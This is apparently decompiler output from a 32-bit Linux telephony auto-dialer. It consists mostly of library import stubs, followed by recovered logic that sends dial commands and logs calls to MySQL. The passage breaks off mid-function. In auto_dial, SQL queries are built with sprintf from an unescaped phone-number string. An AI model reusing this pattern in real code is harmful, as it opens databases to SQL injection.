
/* FUNCTION _init @ 08049108 */

int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  call_gmon_start();
  frame_dummy();
  iVar1 = __do_global_ctors_aux();
  return iVar1;
}



/* FUNCTION FUN_08049120 @ 08049120 */

void FUN_08049120(void)

{
  (*(code *)PTR_080600fc)();
  return;
}



/* FUNCTION abort @ 08049130 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
  (*(code *)PTR_abort_08060100)();
  return;
}



/* FUNCTION __errno_location @ 08049140 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
  int *piVar1;
  
  piVar1 = (int *)(*(code *)PTR___errno_location_08060104)();
  return piVar1;
}



/* FUNCTION inet_ntop @ 08049150 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_inet_ntop_08060108)();
  return pcVar1;
}



/* FUNCTION sprintf @ 08049160 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sprintf_0806010c)();
  return iVar1;
}



/* FUNCTION mysql_options @ 08049170 */

void mysql_options(void)

{
  (*(code *)PTR_mysql_options_08060110)();
  return;
}



/* FUNCTION srand @ 08049180 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
  (*(code *)PTR_srand_08060114)();
  return;
}



/* FUNCTION open @ 08049190 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open_08060118)();
  return iVar1;
}



/* FUNCTION connect @ 080491a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_0806011c)();
  return iVar1;
}



/* FUNCTION mmap @ 080491b0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_mmap_08060120)();
  return pvVar1;
}



/* FUNCTION getpid @ 080491c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_getpid_08060124)();
  return _Var1;
}



/* FUNCTION strerror @ 080491d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strerror_08060128)();
  return pcVar1;
}



/* FUNCTION getsockname @ 080491e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockname_0806012c)();
  return iVar1;
}



/* FUNCTION __cxa_atexit @ 080491f0 */

void __cxa_atexit(void)

{
  (*(code *)PTR___cxa_atexit_08060130)();
  return;
}



/* FUNCTION random @ 08049200 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_random_08060134)();
  return lVar1;
}



/* FUNCTION mysql_query @ 08049210 */

void mysql_query(void)

{
  (*(code *)PTR_mysql_query_08060138)();
  return;
}



/* FUNCTION signal @ 08049220 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  __sighandler_t p_Var1;
  
  p_Var1 = (__sighandler_t)(*(code *)PTR_signal_0806013c)();
  return p_Var1;
}



/* FUNCTION __gmon_start__ @ 08049230 */

void __gmon_start__(void)

{
  (*(code *)PTR___gmon_start___08060140)();
  return;
}



/* FUNCTION realloc @ 08049240 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_realloc_08060144)();
  return pvVar1;
}



/* FUNCTION localtime @ 08049250 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
  tm *ptVar1;
  
  ptVar1 = (tm *)(*(code *)PTR_localtime_08060148)();
  return ptVar1;
}



/* FUNCTION strchr @ 08049260 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strchr_0806014c)();
  return pcVar1;
}



/* FUNCTION vsnprintf @ 08049270 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_vsnprintf_08060150)();
  return iVar1;
}



/* FUNCTION getenv @ 08049280 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_getenv_08060154)();
  return pcVar1;
}



/* FUNCTION calloc @ 08049290 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_calloc_08060158)();
  return pvVar1;
}



/* FUNCTION system @ 080492a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int system(char *__command)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_system_0806015c)();
  return iVar1;
}



/* FUNCTION strncpy @ 080492b0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strncpy_08060160)();
  return pcVar1;
}



/* FUNCTION write @ 080492c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_write_08060164)();
  return sVar1;
}



/* FUNCTION sendto @ 080492d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendto_08060168)();
  return sVar1;
}



/* FUNCTION listen @ 080492e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_listen_0806016c)();
  return iVar1;
}



/* FUNCTION mysql_store_result @ 080492f0 */

void mysql_store_result(void)

{
  (*(code *)PTR_mysql_store_result_08060170)();
  return;
}



/* FUNCTION sendmsg @ 08049300 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendmsg_08060174)();
  return sVar1;
}



/* FUNCTION fgets @ 08049310 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_fgets_08060178)();
  return pcVar1;
}



/* FUNCTION memset @ 08049320 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memset_0806017c)();
  return pvVar1;
}



/* FUNCTION setitimer @ 08049330 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setitimer_08060180)();
  return iVar1;
}



/* FUNCTION mysql_num_rows @ 08049340 */

void mysql_num_rows(void)

{
  (*(code *)PTR_mysql_num_rows_08060184)();
  return;
}



/* FUNCTION __libc_start_main @ 08049350 */

void __libc_start_main(void)

{
  (*(code *)PTR___libc_start_main_08060188)();
  return;
}



/* FUNCTION htons @ 08049360 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_htons_0806018c)();
  return uVar1;
}



/* FUNCTION read @ 08049370 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_read_08060190)();
  return sVar1;
}



/* FUNCTION perror @ 08049380 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
  (*(code *)PTR_perror_08060194)();
  return;
}



/* FUNCTION gettimeofday @ 08049390 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gettimeofday_08060198)();
  return iVar1;
}



/* FUNCTION strtol @ 080493a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_strtol_0806019c)();
  return lVar1;
}



/* FUNCTION free @ 080493b0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
  (*(code *)PTR_free_080601a0)();
  return;
}



/* FUNCTION ioctl @ 080493c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_ioctl_080601a4)();
  return iVar1;
}



/* FUNCTION socket @ 080493d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_socket_080601a8)();
  return iVar1;
}



/* FUNCTION __ctype_b_loc @ 080493e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
  ushort **ppuVar1;
  
  ppuVar1 = (ushort **)(*(code *)PTR___ctype_b_loc_080601ac)();
  return ppuVar1;
}



/* FUNCTION inet_aton @ 080493f0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_inet_aton_080601b0)();
  return iVar1;
}



/* FUNCTION fclose @ 08049400 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fclose_080601b4)();
  return iVar1;
}



/* FUNCTION ntohs @ 08049410 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_ntohs_080601b8)();
  return uVar1;
}



/* FUNCTION fsync @ 08049420 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fsync_080601bc)();
  return iVar1;
}



/* FUNCTION memcpy @ 08049430 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memcpy(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memcpy_080601c0)();
  return pvVar1;
}



/* FUNCTION mysql_free_result @ 08049440 */

void mysql_free_result(void)

{
  (*(code *)PTR_mysql_free_result_080601c4)();
  return;
}



/* FUNCTION fopen @ 08049450 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)(*(code *)PTR_fopen_080601c8)();
  return pFVar1;
}



/* FUNCTION unlink @ 08049460 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_unlink_080601cc)();
  return iVar1;
}



/* FUNCTION feof @ 08049470 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int feof(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_feof_080601d0)();
  return iVar1;
}



/* FUNCTION strcpy @ 08049480 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcpy_080601d4)();
  return pcVar1;
}



/* FUNCTION mysql_affected_rows @ 08049490 */

void mysql_affected_rows(void)

{
  (*(code *)PTR_mysql_affected_rows_080601d8)();
  return;
}



/* FUNCTION printf @ 080494a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_printf_080601dc)();
  return iVar1;
}



/* FUNCTION ctime @ 080494b0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * ctime(time_t *__timer)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_ctime_080601e0)();
  return pcVar1;
}



/* FUNCTION bind @ 080494c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_bind_080601e4)();
  return iVar1;
}



/* FUNCTION atol @ 080494d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_atol_080601e8)();
  return lVar1;
}



/* FUNCTION atoi @ 080494e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_atoi_080601ec)();
  return iVar1;
}



/* FUNCTION strcasecmp @ 080494f0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcasecmp_080601f0)();
  return iVar1;
}



/* FUNCTION close @ 08049500 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_close_080601f4)();
  return iVar1;
}



/* FUNCTION fwrite @ 08049510 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_fwrite_080601f8)();
  return sVar1;
}



/* FUNCTION fprintf @ 08049520 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fprintf_080601fc)();
  return iVar1;
}



/* FUNCTION strstr @ 08049530 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strstr(char *__haystack,char *__needle)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strstr_08060200)();
  return pcVar1;
}



/* FUNCTION time @ 08049540 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
  time_t tVar1;
  
  tVar1 = (*(code *)PTR_time_08060204)();
  return tVar1;
}



/* FUNCTION malloc @ 08049550 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_malloc_08060208)();
  return pvVar1;
}



/* FUNCTION gethostname @ 08049560 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gethostname_0806020c)();
  return iVar1;
}



/* FUNCTION mysql_init @ 08049570 */

void mysql_init(void)

{
  (*(code *)PTR_mysql_init_08060210)();
  return;
}



/* FUNCTION strtok @ 08049580 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strtok(char *__s,char *__delim)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strtok_08060214)();
  return pcVar1;
}



/* FUNCTION poll @ 08049590 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_poll_08060218)();
  return iVar1;
}



/* FUNCTION sleep @ 080495a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint sleep(uint __seconds)

{
  uint uVar1;
  
  uVar1 = (*(code *)PTR_sleep_0806021c)();
  return uVar1;
}



/* FUNCTION mysql_real_query @ 080495b0 */

void mysql_real_query(void)

{
  (*(code *)PTR_mysql_real_query_08060220)();
  return;
}



/* FUNCTION readlink @ 080495c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_readlink_08060224)();
  return sVar1;
}



/* FUNCTION strcat @ 080495d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcat_08060228)();
  return pcVar1;
}



/* FUNCTION puts @ 080495e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int puts(char *__s)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_puts_0806022c)();
  return iVar1;
}



/* FUNCTION recvmsg @ 080495f0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvmsg_08060230)();
  return sVar1;
}



/* FUNCTION setsockopt @ 08049600 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setsockopt_08060234)();
  return iVar1;
}



/* FUNCTION rand @ 08049610 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int rand(void)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_rand_08060238)();
  return iVar1;
}



/* FUNCTION sscanf @ 08049620 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sscanf_0806023c)();
  return iVar1;
}



/* FUNCTION __fxstat @ 08049630 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR___fxstat_08060240)();
  return iVar1;
}



/* FUNCTION gmtime @ 08049640 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * gmtime(time_t *__timer)

{
  tm *ptVar1;
  
  ptVar1 = (tm *)(*(code *)PTR_gmtime_08060244)();
  return ptVar1;
}



/* FUNCTION mysql_real_connect @ 08049650 */

void mysql_real_connect(void)

{
  (*(code *)PTR_mysql_real_connect_08060248)();
  return;
}



/* FUNCTION htonl @ 08049660 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
  uint32_t uVar1;
  
  uVar1 = (*(code *)PTR_htonl_0806024c)();
  return uVar1;
}



/* FUNCTION strncmp @ 08049670 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strncmp_08060250)();
  return iVar1;
}



/* FUNCTION munmap @ 08049680 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_munmap_08060254)();
  return iVar1;
}



/* FUNCTION mysql_errno @ 08049690 */

void mysql_errno(void)

{
  (*(code *)PTR_mysql_errno_08060258)();
  return;
}



/* FUNCTION getsockopt @ 080496a0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockopt_0806025c)();
  return iVar1;
}



/* FUNCTION mtrace @ 080496b0 */

void mtrace(void)

{
  (*(code *)PTR_mtrace_08060260)();
  return;
}



/* FUNCTION snprintf @ 080496c0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_snprintf_08060264)();
  return iVar1;
}



/* FUNCTION strdup @ 080496d0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strdup_08060268)();
  return pcVar1;
}



/* FUNCTION gethostbyname @ 080496e0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
  hostent *phVar1;
  
  phVar1 = (hostent *)(*(code *)PTR_gethostbyname_0806026c)();
  return phVar1;
}



/* FUNCTION recvfrom @ 080496f0 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvfrom_08060270)();
  return sVar1;
}



/* FUNCTION strcmp @ 08049700 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcmp_08060274)();
  return iVar1;
}



/* FUNCTION mysql_error @ 08049710 */

void mysql_error(void)

{
  (*(code *)PTR_mysql_error_08060278)();
  return;
}



/* FUNCTION setenv @ 08049720 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setenv_0806027c)();
  return iVar1;
}



/* FUNCTION exit @ 08049730 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
  (*(code *)PTR_exit_08060280)();
  return;
}



/* FUNCTION mysql_fetch_row @ 08049740 */

void mysql_fetch_row(void)

{
  (*(code *)PTR_mysql_fetch_row_08060284)();
  return;
}



/* FUNCTION mysql_close @ 08049750 */

void mysql_close(void)

{
  (*(code *)PTR_mysql_close_08060288)();
  return;
}



/* FUNCTION _start @ 08049760 */

void processEntry _start(undefined4 param_1,undefined4 param_2,undefined1 param_3)

{
  undefined1 auStack_4 [4];
  
  __libc_start_main(main,param_2,&param_3,__libc_csu_init,__libc_csu_fini,param_1,auStack_4);
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}



/* FUNCTION call_gmon_start @ 08049784 */

undefined4 call_gmon_start(void)

{
  undefined4 uStack_c;
  
  if (PTR___gmon_start___080600ec != (undefined *)0x0) {
    __gmon_start__();
  }
  return uStack_c;
}



/* FUNCTION __do_global_dtors_aux @ 080497b0 */

/* WARNING: Removing unreachable block (ram,0x080497d9) */
/* WARNING: Removing unreachable block (ram,0x080497e0) */

void __do_global_dtors_aux(void)

{
  if (completed_5791 == '\0') {
    completed_5791 = '\x01';
  }
  return;
}



/* FUNCTION frame_dummy @ 08049810 */

/* WARNING: Removing unreachable block (ram,0x08049828) */

void frame_dummy(void)

{
  return;
}



/* FUNCTION delete_human_line_by_name @ 08049834 */

void delete_human_line_by_name(int line_name)

{
  int *piVar1;
  int local_c;
  
                    /* Unresolved local var: datalist_iterator * it@[???] */
  dlog(0,"delete_human_line_by_name","auto_dial.c",0xf,"line name:%d",line_name);
  local_c = datalist_first(human.line_list);
  while( true ) {
    if (local_c == 0) {
      return;
    }
                    /* Unresolved local var: human_line * l@[???] */
    piVar1 = (int *)datalist_itdata(local_c);
    if (*piVar1 == line_name) break;
    local_c = datalist_next(local_c);
  }
  dlog(0,"delete_human_line_by_name","auto_dial.c",0x13,"line name:%d, %d",line_name,*piVar1);
  destroy_timer(piVar1[0xd]);
  datalist_remove_data(human.line_list,piVar1);
  return;
}



/* FUNCTION auto_dial @ 08049915 */

void auto_dial(human_line *line)

{
  char cVar1;
  uint uVar2;
  int iVar3;
  char *pcVar4;
  char *pcVar5;
  char local_415 [1024];
  char local_15;
  undefined4 local_14;
  
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???]
                       Unresolved local var: char[1024] sql@[???] */
  local_14 = 0x56781234;
  local_15 = -0x7d;
  dlog(0,"auto_dial","auto_dial.c",0x21,"line:%d, num:%s, idle;%d, timeout:%d",line->line_name,
       line->num,line->idle,line->timeout);
  if (((line->num[0] == '\0') || (line->idle == 0)) || (line->timeout == 0)) {
    if (line->num[0] == '\0') {
      destroy_timer(line->timer);
      datalist_remove_data(human.line_list,line);
    }
  }
  else {
    checkpoint(0,"auto_dial","auto_dial.c",0x23);
    *(undefined4 *)xchanged->sendbuf = local_14;
    xchanged->sendbuf[4] = local_15;
    *(int *)(xchanged->sendbuf + 8) = line->auto_dial_id;
    *(int *)(xchanged->sendbuf + 0xc) = line->line_name;
    *(int *)(xchanged->sendbuf + 0x10) = line->talk_time;
    uVar2 = 0xffffffff;
    pcVar4 = line->num;
    do {
      if (uVar2 == 0) break;
      uVar2 = uVar2 - 1;
      cVar1 = *pcVar4;
      pcVar4 = pcVar4 + 1;
    } while (cVar1 != '\0');
    xchanged->sendlen = ~uVar2 - 1;
    pcVar4 = line->num;
    pcVar5 = xchanged->sendbuf + 0x14;
    for (iVar3 = xchanged->sendlen; iVar3 != 0; iVar3 = iVar3 + -1) {
      *pcVar5 = *pcVar4;
      pcVar4 = pcVar4 + 1;
      pcVar5 = pcVar5 + 1;
    }
    xchanged->sendlen = xchanged->sendlen + 0x14;
    sendto_cli(xchanged);
    sprintf(local_415,"update dev_line set last_auto_dial_time=now() where line_name=\'%d\'",
            line->line_name);
    db_query(local_415);
    sprintf(local_415,"insert into logs set line_name=\'%d\', log=\'auto dial:%s duration:%d\'",
            line->line_name,line->num,line->talk_time);
    db_query(local_415);
    destroy_timer(line->timer);
    datalist_remove_data(human.line_list,line);
  }
  return;
}



/* FUNCTION human_line_timeout @ 08049b76 */

void human_line_timeout(human_line *line)

{
  checkpoint(0,"human_line_timeout","auto_dial.c",0x3f);
  line->timeout = 1;
  auto_dial(line);
  return;
}



/* FUNCTION check_auto_dial @ 08049bb7 */

void check_auto_dial(int line_name,char *state)

{
  human_line *line;
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  bool bVar5;
  undefined1 uVar6;
  bool bVar7;
  undefined1 uStack00000000;
  int local_14;
  undefined1 local_10 [4];
  
                    /* Unresolved local var: datalist_iterator * it@[???] */
  uVar4 = local_10 + 4 < (undefined1 *)0x60;
  uVar6 = &uStack00000000 == (undefined1 *)0x6c;
  checkpoint();
  dlog();
  iVar1 = 5;
  pbVar2 = (byte *)state;
  pbVar3 = (byte *)"call ";
  do {
    if (iVar1 == 0) break;
    iVar1 = iVar1 + -1;
    uVar4 = *pbVar2 < *pbVar3;
    uVar6 = *pbVar2 == *pbVar3;
    pbVar2 = pbVar2 + 1;
    pbVar3 = pbVar3 + 1;
  } while ((bool)uVar6);
  if ((!(bool)uVar4 && !(bool)uVar6) != (bool)uVar4) {
    return;
  }
  checkpoint();
  local_14 = datalist_first();
  while( true ) {
    if (local_14 == 0) {
      checkpoint();
      return;
    }
                    /* Unresolved local var: human_line * l@[???] */
    line = (human_line *)datalist_itdata();
    if (line->line_name == line_name) break;
    local_14 = datalist_next();
  }
  bVar5 = (char *)0xfffffffa < state;
  bVar7 = (byte *)(state + 5) == (byte *)0x0;
  iVar1 = 4;
  pbVar2 = (byte *)(state + 5);
  pbVar3 = &DAT_0805afec;
  do {
    if (iVar1 == 0) break;
    iVar1 = iVar1 + -1;
    bVar5 = *pbVar2 < *pbVar3;
    bVar7 = *pbVar2 == *pbVar3;
    pbVar2 = pbVar2 + 1;
    pbVar3 = pbVar3 + 1;
  } while (bVar7);
  if ((!bVar5 && !bVar7) != bVar5) {
    bVar5 = (char *)0xfffffffa < state;
    bVar7 = (byte *)(state + 5) == (byte *)0x0;
    iVar1 = 0xb;
    pbVar2 = (byte *)(state + 5);
    pbVar3 = (byte *)"CHANGE LINE";
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      bVar5 = *pbVar2 < *pbVar3;
      bVar7 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while (bVar7);
    if ((!bVar5 && !bVar7) != bVar5) {
      bVar5 = (char *)0xfffffffa < state;
      bVar7 = (byte *)(state + 5) == (byte *)0x0;
      iVar1 = 10;
      pbVar2 = (byte *)(state + 5);
      pbVar3 = (byte *)"CLINE FAIL";
      do {
        if (iVar1 == 0) break;
        iVar1 = iVar1 + -1;
        bVar5 = *pbVar2 < *pbVar3;
        bVar7 = *pbVar2 == *pbVar3;
        pbVar2 = pbVar2 + 1;
        pbVar3 = pbVar3 + 1;
      } while (bVar7);
      if ((!bVar5 && !bVar7) != bVar5) {
        line->idle = 0;
        return;
      }
    }
  }
  line->idle = 1;
  auto_dial(line);
  return;
}



/* FUNCTION rand_num @ 08049daa */

char * rand_num(char *num)

{
  int iVar1;
  char *local_18;
  char *local_10;
  int local_c;
  int local_8;
  
  local_c = 0;
                    /* Unresolved local var: char * p@[???]
                       Unresolved local var: int count@[???]
                       Unresolved local var: int i@[???] */
  for (local_10 = num; *local_10 != '\0'; local_10 = local_10 + 1) {
    if (*local_10 == ',') {
      local_c = local_c + 1;
    }
